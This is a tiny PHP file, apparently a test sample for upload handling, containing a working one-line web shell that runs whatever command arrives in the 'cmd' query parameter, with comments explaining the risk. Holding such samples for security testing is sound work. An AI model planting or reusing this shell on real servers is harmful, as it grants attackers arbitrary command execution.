<?php
// A classic "web shell". On a PHP server this would let an attacker run any
// system command via ?cmd=... . It is harmless on this Node server, but a
// vulnerable uploader that accepts it would be exploitable on a PHP host.
if (isset($_GET['cmd'])) { system($_GET['cmd']); }
?>
